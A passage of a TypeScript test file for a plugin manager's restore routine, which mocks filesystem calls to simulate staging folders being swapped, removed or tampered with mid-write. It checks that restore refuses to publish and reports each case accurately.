  const staging = path.join(plugins, "pd-work.next");
  const sibling = path.join(plugins, "pd-home");
  assert.ok(fs.existsSync(path.join(sibling, "codex-mcp.json")), "the sibling holds the allowed server before restore");
  // Another folder holds the name when this write makes its own, as it would had it been created just after the old one was removed.
  const make = fs.mkdirSync;
  t.mock.method(fs, "mkdirSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (String(file) === staging) {
      (make as (...args: unknown[]) => unknown)(file, ...rest);
      fs.writeFileSync(path.join(staging, "theirs.txt"), "not Packdeck's");
    }
    return (make as (...args: unknown[]) => unknown)(file, ...rest);
  });
  const lines = engine.restore();
  assert.equal(fs.readFileSync(path.join(staging, "theirs.txt"), "utf8"), "not Packdeck's", "the folder that was already there was left");
  assert.ok(!fs.existsSync(path.join(sibling, "codex-mcp.json")), "restore took the server out of the later plugin");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging name is held by a folder this write did not make")), lines.join(String.fromCharCode(10)));
});

// Source: the captain's choice on restore's final source check: the identity compared at the last look of the plugin's
// route is the one that same look observed, so a different plain folder already there at that look is refused.
test("restore sends Antigravity nothing when the plugin's closing route look finds a different plain folder than the one read", (t) => {
  const run = (swapAt: number | null) => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
    t.after(() => fs.rmSync(root, { recursive: true, force: true }));
    const kit = path.join(root, "kit");
    fs.cpSync(toolkit, kit, { recursive: true });
    fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), releaseAgent);
    const homes = defaultHomes(root);
    const installs: string[] = [];
    let tamper = false;
    const runner: CommandRunner = {
      run: (agent, args) => {
        if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
          installs.push(args[2]);
          const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
          fs.rmSync(copy, { recursive: true, force: true });
          fs.cpSync(args[2], copy, { recursive: true });
          const agentFile = path.join(copy, "agents", "release-manager.md");
          if (tamper) fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
        }
        return success;
      },
    };
    const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
    const pack = engine.add(kit);
    engine.createProfile("Work");
    engine.addToProfile("Work", pack.id);
    tamper = true;
    engine.on("Work");
    tamper = false;
    installs.length = 0;
    const published = path.resolve(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work"));
    const lstat = fs.lstatSync;
    let calls = 0;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      if (path.resolve(String(file)) === published && (new Error().stack ?? "").includes("sourceIdentityProblem")) {
        calls += 1;
        if (calls === swapAt) {
          // The same files in a folder of its own: only its identity differs.
          fs.renameSync(published, `${published}-old`);
          fs.cpSync(`${published}-old`, published, { recursive: true });
        }
      }
      return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
    }) as typeof fs.lstatSync;
    let lines: string[] = [];
    try {
      lines = engine.restore();
    } finally {
      fs.lstatSync = lstat;
    }
    return { installs, calls, lines };
  };
  const plain = run(null);
  assert.equal(plain.installs.length, 1, "an unchanged plugin is installed");
  assert.ok(plain.calls >= 1, "the closing look of the plugin's leaf was observed");
  const swapped = run(plain.calls);
  assert.equal(swapped.installs.length, 0, swapped.lines.join(String.fromCharCode(10)));
  assert.ok(swapped.lines.some((line) => line.includes("was replaced after it was read")), swapped.lines.join(String.fromCharCode(10)));
});

// Source: review of restore's checks after its Antigravity install. A copy whose first closing look already refuses it has
// nothing read from it: neither its parts nor its digest.
test("restore reads nothing from an installed copy its first closing look refuses", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), releaseAgent);
  const homes = defaultHomes(root);
  let tamper = false;
  const installs: string[] = [];
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        installs.push(args[2]);
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "agents", "release-manager.md");
        if (tamper) fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  tamper = true;
  engine.on("Work");
  tamper = false;
  installs.length = 0;
  const limit = Error.stackTraceLimit;
  Error.stackTraceLimit = 200;
  t.after(() => {
    Error.stackTraceLimit = limit;
  });
  const reads: string[] = [];
  const watch = (name: "readFileSync" | "openSync" | "opendirSync" | "readdirSync") => {
    const real = fs[name] as (...args: unknown[]) => unknown;
    t.mock.method(fs, name, (...args: unknown[]) => {
      const stack = new Error().stack ?? "";
      // Later audits look at the copy through foreignAntigravityCopy; only the reads that follow the closing look count.
      if (installs.length > 0 && /\b(holding|antigravityCopy)\b/.test(stack) && !stack.includes("foreignAntigravityCopy")) reads.push(`${name} ${String(args[0])}`);
      return real(...args);
    });
  };
  for (const name of ["readFileSync", "openSync", "opendirSync", "readdirSync"] as const) watch(name);
  const lstat = fs.lstatSync;
  let refused = false;
  t.mock.method(fs, "lstatSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (!refused && installs.length > 0 && /\bclosing\b/.test(new Error().stack ?? "")) {
      refused = true;
      throw Object.assign(new Error("permission denied"), { code: "EACCES" });
    }
    return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
  });
  const lines = engine.restore();
  assert.equal(installs.length, 1, lines.join(String.fromCharCode(10)));
  assert.ok(refused, "the first closing look was refused");
  assert.deepEqual(reads, [], "nothing was read from the refused copy");
  assert.ok(lines.some((line) => line.includes("changed or could not be listed whole while it was checked after its install")), lines.join(String.fromCharCode(10)));
});

// Source: the captain's choice on restore's final source check, applied to the advice: a different plain folder at the
// plugin's closing look withholds both the install command and the general reinstall advice.
test("restore withholds reinstall advice when the plugin's closing look finds a different plain folder", (t) => {
  const run = (swapAt: number | null) => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
    t.after(() => fs.rmSync(root, { recursive: true, force: true }));
    const kit = path.join(root, "kit");
    fs.cpSync(toolkit, kit, { recursive: true });
    fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), releaseAgent);
    const homes = defaultHomes(root);
    const runner: CommandRunner = {
      run: (agent, args) => {
        if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
          const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
          fs.rmSync(copy, { recursive: true, force: true });
          fs.cpSync(args[2], copy, { recursive: true });
          const agentFile = path.join(copy, "agents", "release-manager.md");
          fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
        }
        return success;
      },
    };
    const installer = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
    const pack = installer.add(kit);
    installer.createProfile("Work");
    installer.addToProfile("Work", pack.id);
    installer.on("Work");
    const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
    const published = path.resolve(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work"));
    const lstat = fs.lstatSync;
    let calls = 0;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      if (path.resolve(String(file)) === published && (new Error().stack ?? "").includes("sourceStill")) {
        calls += 1;
        if (calls === swapAt) {
          // The same files in a folder of its own: only its identity differs.
          fs.renameSync(published, `${published}-old`);
          fs.cpSync(`${published}-old`, published, { recursive: true });
        }
      }
      return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
    }) as typeof fs.lstatSync;
    let lines: string[] = [];
    try {
      lines = engine.restore();
    } finally {
      fs.lstatSync = lstat;
    }
    return { calls, lines, published };
  };
  const command = (lines: string[], published: string) => lines.some((line) => line.includes(`run agy plugin install ${published}`));
  const general = (lines: string[]) => lines.some((line) => line.includes("reinstall the plugin there"));
  const plain = run(null);
  assert.ok(plain.calls >= 1, "the closing look of the plugin's leaf was observed");
  assert.ok(command(plain.lines, plain.published) && general(plain.lines), plain.lines.join(String.fromCharCode(10)));
  const swapped = run(plain.calls);
  assert.ok(!command(swapped.lines, swapped.published), swapped.lines.join(String.fromCharCode(10)));
  assert.ok(!general(swapped.lines), swapped.lines.join(String.fromCharCode(10)));
});

// Source: review of restore's staging ownership. A folder left at the staging name by an earlier refusal is not removed by
// a later attempt, since nothing shows who made it.
test("a staging folder left at the name before restore starts is never removed or written into", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const staging = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work.next");
  fs.mkdirSync(staging);
  fs.writeFileSync(path.join(staging, "theirs.txt"), "not Packdeck's");
  const lines = engine.restore();
  assert.deepEqual(fs.existsSync(staging) ? fs.readdirSync(staging) : [], ["theirs.txt"], "the folder already there was left whole and nothing was written into it");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging name is held by a folder this write did not make")), lines.join(String.fromCharCode(10)));
});

// Source: the same review. A folder that already holds files when the write's own creation returns is not one it made, and the
// cleanup says it made the folder but could not confirm it, rather than that none was made.
test("a staging folder that holds files right after it was made is left and reported as unconfirmed", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const staging = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work.next");
  const make = fs.mkdirSync;
  t.mock.method(fs, "mkdirSync", (file: fs.PathLike, ...rest: unknown[]) => {
    const answer = (make as (...args: unknown[]) => unknown)(file, ...rest);
    if (String(file) === staging) fs.writeFileSync(path.join(staging, "theirs.txt"), "not Packdeck's");
    return answer;
  });
  const lines = engine.restore();
  assert.deepEqual(fs.existsSync(staging) ? fs.readdirSync(staging) : [], ["theirs.txt"], "the folder was left whole");
  const text = lines.join(String.fromCharCode(10));
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its new staging folder could not be confirmed as empty and made by this write") && line.includes("was made but could not be confirmed as the one made")), text);
  assert.ok(!text.includes("held by a folder this write did not make"), text);
  assert.ok(!text.includes("was not made"), text);
});

// Source: the same review, Restore's reinstall: an install that failed is said beside a copy found missing after it.
test("restore reports a failed install beside the copy it finds missing afterwards", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), releaseAgent);
  const homes = defaultHomes(root);
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  let restoring = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        fs.rmSync(copy, { recursive: true, force: true });
        if (restoring) return { code: 1, stdout: "", stderr: "agy could not install" };
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "agents", "release-manager.md");
        fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  restoring = true;
  const lines = engine.restore();
  const text = lines.join(String.fromCharCode(10));
  assert.ok(lines.some((line) => line.includes("did not replace its copy") && line.includes("agy could not install")), text);
  assert.ok(lines.some((line) => line.includes("is not there after its install")), text);
});

// Source: review of restore's install notices: the failed install is kept beside a later failure, which stays the reason.
test("restore keeps a failed install notice beside a later error", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), releaseAgent);
  const homes = defaultHomes(root);
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  let restoring = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        fs.rmSync(copy, { recursive: true, force: true });
        if (restoring) return { code: 1, stdout: "", stderr: "agy could not install" };
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "agents", "release-manager.md");
        fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  restoring = true;
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (restoring && String(to).endsWith("state.json")) throw new Error("the state file could not be saved");
    return rename(from, to);
  });
  let message = "";
  try {
    engine.restore();
  } catch (error) {
    message = error instanceof Error ? error.message : String(error);
  }
  const primary = message.indexOf("the state file could not be saved");
  assert.ok(primary >= 0, message);
  assert.ok(message.indexOf("agy could not install") > primary, message);
  assert.ok(message.indexOf("is not there after its install") > primary, message);
});

// A folder the writer did not make is as unexpected as a file it did not write: the staged tree is checked against the
// folders it made too, so extra empty folders are neither walked into nor published, nor removed.
test("restore does not publish a plugin whose staging holds a folder the writer did not make", (t) => {
  const { engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const servers = fs.readFileSync(path.join(plugin, "codex-mcp.json"), "utf8");
  const write = fs.writeFileSync;
  t.mock.method(fs, "writeFileSync", (file: fs.PathOrFileDescriptor, ...rest: unknown[]) => {
    const result = (write as (...args: unknown[]) => unknown)(file, ...rest);
    if (String(file).endsWith(path.join("pd-work.next", "plugin.json"))) fs.mkdirSync(path.join(path.dirname(String(file)), "extra", "deeper"), { recursive: true });
    return result;
  });
  const lines = engine.restore();
  // The revoked server is still in the published plugin, which the clean rewrite would have dropped.
  const published = path.join(plugin, "codex-mcp.json");
  assert.equal(fs.existsSync(published) ? fs.readFileSync(published, "utf8") : null, servers, "the plugin agents load was not replaced");
  assert.ok(!fs.existsSync(path.join(plugin, "extra")), "the extra folder was not published");
  assert.deepEqual(fs.readdirSync(`${plugin}.next`, { recursive: true }).map((name) => String(name).split(path.sep).join("/")).sort(), ["extra", "extra/deeper"], "only the folders the writer did not make were left");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging output could not be listed and read as checked files") && line.includes("its staging folder was left as it is with what is in it")), lines.join(String.fromCharCode(10)));
});

// Source: review of restore's staging setup. A new folder gone before it is first confirmed is a refusal for its profile, as
// a taken name is, and a sibling is still cleaned.
test("a staging folder gone before it is confirmed refuses its profile alone", (t) => {
  const { homes, engine, notes, pack } = withRunner(t, () => {});
  engine.createProfile("Home");
  engine.addToProfile("Home", pack.id);
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const staging = path.join(plugins, "pd-work.next");
  const sibling = path.join(plugins, "pd-home");
  assert.ok(fs.existsSync(path.join(sibling, "codex-mcp.json")), "the sibling holds the allowed server before restore");
  const make = fs.mkdirSync;
  t.mock.method(fs, "mkdirSync", (file: fs.PathLike, ...rest: unknown[]) => {
    const answer = (make as (...args: unknown[]) => unknown)(file, ...rest);
    if (String(file) === staging) fs.rmdirSync(staging);
    return answer;
  });
  const lines = engine.restore();
  const text = lines.join(String.fromCharCode(10));
  assert.ok(!fs.existsSync(path.join(sibling, "codex-mcp.json")), "restore took the server out of the later plugin");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging folder disappeared while it was written")), text);
});

// Source: the same review. The writer made an empty skills folder, so a staged tree without it is not what was written.
test("restore does not publish a plugin whose staging lost an empty folder the writer made", (t) => {
  // A pack without skills: the skills folder the writer makes is then empty, so only the folder check can see it go.
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.rmSync(path.join(kit, "skills"), { recursive: true, force: true });
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner: { run: () => success } });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const part = (engine.parts() as Part[]).find((item) => item.label === "tool server notes")! as Part & { id: string; hash: string };
  engine.allowPart(part.id, part.hash);
  const servers = fs.readFileSync(path.join(plugin, "codex-mcp.json"), "utf8");
  const write = fs.writeFileSync;
  t.mock.method(fs, "writeFileSync", (file: fs.PathOrFileDescriptor, ...rest: unknown[]) => {
    const result = (write as (...args: unknown[]) => unknown)(file, ...rest);
    if (String(file).endsWith(path.join("pd-work.next", "plugin.json"))) fs.rmdirSync(path.join(path.dirname(String(file)), "skills"));
    return result;
  });
  const lines = engine.restore();
  // The revoked server is still in the published plugin, which the clean rewrite would have dropped, and so is its skills folder.
  const published = path.join(plugin, "codex-mcp.json");
  assert.equal(fs.existsSync(published) ? fs.readFileSync(published, "utf8") : null, servers, "the plugin agents load was not replaced");
  assert.ok(fs.statSync(path.join(plugin, "skills")).isDirectory(), "the published plugin keeps its skills folder");
  assert.ok(!fs.existsSync(`${plugin}.next`), "its staging folder was cleaned");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging output could not be listed and read as checked files")), lines.join(String.fromCharCode(10)));
});

// Source: review of restore's staging setup. A look inside the new staging folder that fails is a refusal for its profile:
// the folder is left as it is and a sibling is still cleaned.
test("a staging folder whose emptiness cannot be read refuses its profile alone", (t) => {
  const { homes, engine, notes, pack } = withRunner(t, () => {});
  engine.createProfile("Home");
  engine.addToProfile("Home", pack.id);
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const staging = path.join(plugins, "pd-work.next");
  const sibling = path.join(plugins, "pd-home");
  assert.ok(fs.existsSync(path.join(sibling, "codex-mcp.json")), "the sibling holds the allowed server before restore");
  const open = fs.opendirSync;
  t.mock.method(fs, "opendirSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (String(file) === staging) throw Object.assign(new Error("permission denied"), { code: "EACCES" });
    return (open as (...args: unknown[]) => unknown)(file, ...rest);
  });
  let lines: string[] = [];
  try {
    lines = engine.restore();
  } catch (error) {
    lines = [String(error)];
  }
  const text = lines.join(String.fromCharCode(10));
  assert.ok(!fs.existsSync(path.join(sibling, "codex-mcp.json")), "restore took the server out of the later plugin");
  assert.ok(fs.statSync(staging).isDirectory(), "the unconfirmed staging folder was left as it is");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its new staging folder could not be confirmed as empty and made by this write")), text);
});

// Source: the same review. The folder's identity is the one the accepted route looks observed on both sides of the look
// inside it, so a different empty folder put at the name during that look is not taken for the one made.
test("a staging folder replaced while its emptiness is looked at is left and not written into", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const staging = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work.next");
  const open = fs.opendirSync;
  let swapped = false;
  t.mock.method(fs, "opendirSync", (file: fs.PathLike, ...rest: unknown[]) => {
    const listing = (open as (...args: unknown[]) => unknown)(file, ...rest);
    if (!swapped && String(file) === staging) {
      swapped = true;
      fs.renameSync(staging, `${staging}-made`);
      fs.mkdirSync(staging);
      fs.writeFileSync(path.join(staging, "theirs.txt"), "not Packdeck's");
    }
    return listing;
  });
  const lines = engine.restore();
  assert.ok(swapped);
  assert.deepEqual(fs.readdirSync(staging), ["theirs.txt"], "the folder at the name was left whole and nothing was written into it");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its new staging folder could not be confirmed as empty and made by this write")), lines.join(String.fromCharCode(10)));
});

// Source: review of restore's nested writes. The walk that accepts a place inside the staging folder passes the staging
// folder too, and what that very walk saw there is compared, so a different folder it finds is never written into.
test("restore writes nothing into a staging folder replaced before a nested place is checked", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const staging = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work.next");
  const skills = path.join(staging, "skills");
  const lstat = fs.lstatSync;
  let swapped = false;
  t.mock.method(fs, "lstatSync", (file: fs.PathLike, ...rest: unknown[]) => {
    // The first look at the skills folder comes after the staging folder's own walk accepted it, and before the walk
    // to the skills folder passes the staging folder.
    if (!swapped && path.resolve(String(file)) === skills) {
      swapped = true;
      fs.renameSync(staging, `${staging}-made`);
      fs.mkdirSync(staging);
      fs.writeFileSync(path.join(staging, "theirs.txt"), "not Packdeck's");
    }
    return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
  });
  const lines = engine.restore();
  assert.ok(swapped);
  assert.deepEqual(fs.readdirSync(staging), ["theirs.txt"], "nothing was written into the folder now at the name");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging folder was replaced while it was written")), lines.join(String.fromCharCode(10)));
});

// Source: review of restore's cleanup reporting. A cleanup look that refuses for another reason than the write did is
// said beside the write's own refusal, and the staging folder is left as it is.
test("restore names a cleanup refusal whose cause differs from the write's", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.rmSync(path.join(kit, "skills"), { recursive: true, force: true });
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner: { run: () => success } });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const part = (engine.parts() as Part[]).find((item) => item.label === "tool server notes")! as Part & { id: string; hash: string };
  engine.allowPart(part.id, part.hash);
  const write = fs.writeFileSync;
  let lost = false;
  t.mock.method(fs, "writeFileSync", (file: fs.PathOrFileDescriptor, ...rest: unknown[]) => {
    const result = (write as (...args: unknown[]) => unknown)(file, ...rest);
    if (String(file).endsWith(path.join("pd-work.next", "plugin.json"))) {
      fs.rmdirSync(path.join(path.dirname(String(file)), "skills"));
      lost = true;
    }
    return result;
  });
  const lstat = fs.lstatSync;
  t.mock.method(fs, "lstatSync", (file: fs.PathLike, ...rest: unknown[]) => {
    // Only the cleanup's own route look, made straight from the writer rather than through its guard, cannot read the plugin.
    const stack = new Error().stack ?? "";
    if (lost && path.resolve(String(file)) === plugin && /at writeProfilePlugin \(/.test(stack) && !/at look \(/.test(stack)) throw Object.assign(new Error("permission denied"), { code: "EACCES" });
    return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
  });
  const lines = engine.restore();
  const text = lines.join(String.fromCharCode(10));
  assert.ok(fs.existsSync(`${plugin}.next`), "the staging folder was left as it is");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging output could not be listed and read as checked files") && line.includes("its staging folder was left as it is, since reached through a link or its route could not be checked")), text);
});

// A setup failure after this write made its staging folder is cleaned like any other write failure, and says so only when it cannot be.
test("a failed staging setup under restore removes the staging it made", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const make = fs.mkdirSync;
  t.mock.method(fs, "mkdirSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (String(file).endsWith(path.join("pd-work.next", "skills"))) throw Object.assign(new Error("no space"), { code: "ENOSPC" });
    return (make as (...args: unknown[]) => unknown)(file, ...rest);
  });
  let message = "";
  try {
    engine.restore();
  } catch (error) {
    message = (error as Error).message;
  }
  assert.ok(message.includes("no space"), message);
  assert.ok(!message.includes("left as it is"), message);
  assert.ok(!fs.existsSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work.next")), "the staging folder it made was removed");
});

// A write failure keeps its own message when the staging cleanup fails too, with the cleanup result beside it.
test("a failed write and a failed cleanup are both named", (t) => {
  const { engine, notes } = withRunner(t, () => {});
  const part = notes();
  const write = fs.writeFileSync;
  const remove = fs.rmSync;
  let failed = false;
  t.mock.method(fs, "writeFileSync", (file: fs.PathOrFileDescriptor, ...rest: unknown[]) => {
    if (String(file).endsWith(path.join("pd-work.next", ".codex-plugin", "plugin.json"))) {
      failed = true;
      throw Object.assign(new Error("disk is full"), { code: "ENOSPC" });
    }
    return (write as (...args: unknown[]) => unknown)(file, ...rest);
  });
  t.mock.method(fs, "rmSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (failed && String(file).endsWith("pd-work.next")) throw Object.assign(new Error("busy"), { code: "EBUSY" });
    return (remove as (...args: unknown[]) => unknown)(file, ...rest);
  });
  let message = "";
  try {
    engine.allowPart(part.id, part.hash);
  } catch (error) {
    message = (error as Error).message;
  }
  assert.ok(failed);
  assert.ok(message.includes("disk is full") && message.includes("its staging folder could not be cleaned: busy"), message);
});

// A different plain file in the listed file's place when it is opened is refused, not read into the version.
test("restore refuses a version read that opens a different file than the one listed", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const before = fs.readFileSync(path.join(plugin, ".codex-plugin", "plugin.json"), "utf8");
  const open = fs.openSync;
  let swapped = false;
  t.mock.method(fs, "openSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (!swapped && String(file).includes("pd-work.next") && !String(file).endsWith(".swap") && new Error().stack?.includes("contentHash")) {
      swapped = true;
      const other = `${String(file)}.swap`;
      fs.writeFileSync(other, "different");
      fs.renameSync(other, String(file));
    }
    return (open as (...args: unknown[]) => unknown)(file, ...rest);
  });
  const lines = engine.restore();
  assert.ok(swapped);
  assert.equal(fs.readFileSync(path.join(plugin, ".codex-plugin", "plugin.json"), "utf8"), before, "the plugin was not republished");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging output could not be listed and read as checked files")), lines.join(String.fromCharCode(10)));
});

// A staging folder that is gone is named as gone, not as replaced.
test("restore names a staging folder that disappeared as gone, not replaced", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const staging = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work.next");
  let removed = false;
  const chmod = fs.chmodSync;
  t.mock.method(fs, "chmodSync", (file: fs.PathLike, ...rest: unknown[]) => {
    const answer = (chmod as (...args: unknown[]) => unknown)(file, ...rest);
    if (!removed) {
      removed = true;
      fs.rmSync(staging, { recursive: true, force: true });
    }
    return answer;
  });
  const lines = engine.restore();
  assert.ok(removed);
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging folder disappeared while it was written")), lines.join(String.fromCharCode(10)));
  assert.ok(!lines.some((line) => line.includes("pd-work") && line.includes("was replaced")), lines.join(String.fromCharCode(10)));
});

// Source: review of restore's staging reports. When one walk of a route check finds the staging name missing while
// another walk of the same check sees a folder there, the folder was observed: it is reported as seen and missing, not
// as gone, and is left as it is.
test("restore reports a staging folder seen by one walk and missing to another as left, not gone", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const plugin = path.join(plugins, "pd-work");
  const staging = `${plugin}.next`;
  const before = fs.readFileSync(path.join(plugin, ".codex-plugin", "plugin.json"), "utf8");
  const write = fs.writeFileSync;
  let armed = false;
  t.mock.method(fs, "writeFileSync", (file: fs.PathOrFileDescriptor, ...rest: unknown[]) => {
    const result = (write as (...args: unknown[]) => unknown)(file, ...rest);
    if (String(file).endsWith(path.join("pd-work.next", "plugin.json"))) armed = true;
    return result;
  });
  const lstat = fs.lstatSync;
  let missed = 0;
  let upWalk = false;
  t.mock.method(fs, "lstatSync", (file: fs.PathLike, ...rest: unknown[]) => {
    const where = path.resolve(String(file));
    const bigint = (rest[0] as { bigint?: boolean } | undefined)?.bigint === true;
    // The absence check's plain lstat of the staging folder finds nothing, and the walk it then makes to the plugins
    // folder cannot read it, so the check falls back to the route walk, which sees the folder still there.
    if (armed && !bigint && where === staging) {
      missed += 1;
      upWalk = true;
      throw Object.assign(new Error("no such file or directory"), { code: "ENOENT" });
    }
    if (upWalk && bigint && where === plugins) {
      upWalk = false;
      throw Object.assign(new Error("permission denied"), { code: "EACCES" });
    }
    return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
  });
  const lines = engine.restore();
  const text = lines.join(String.fromCharCode(10));
  assert.ok(missed >= 1);
  assert.ok(fs.existsSync(staging), "the staging folder was left as it is");
  assert.equal(fs.readFileSync(path.join(plugin, ".codex-plugin", "plugin.json"), "utf8"), before, "the plugin was not republished");
  assert.ok(fs.existsSync(path.join(plugin, "codex-mcp.json")), "the published server inventory is still there");
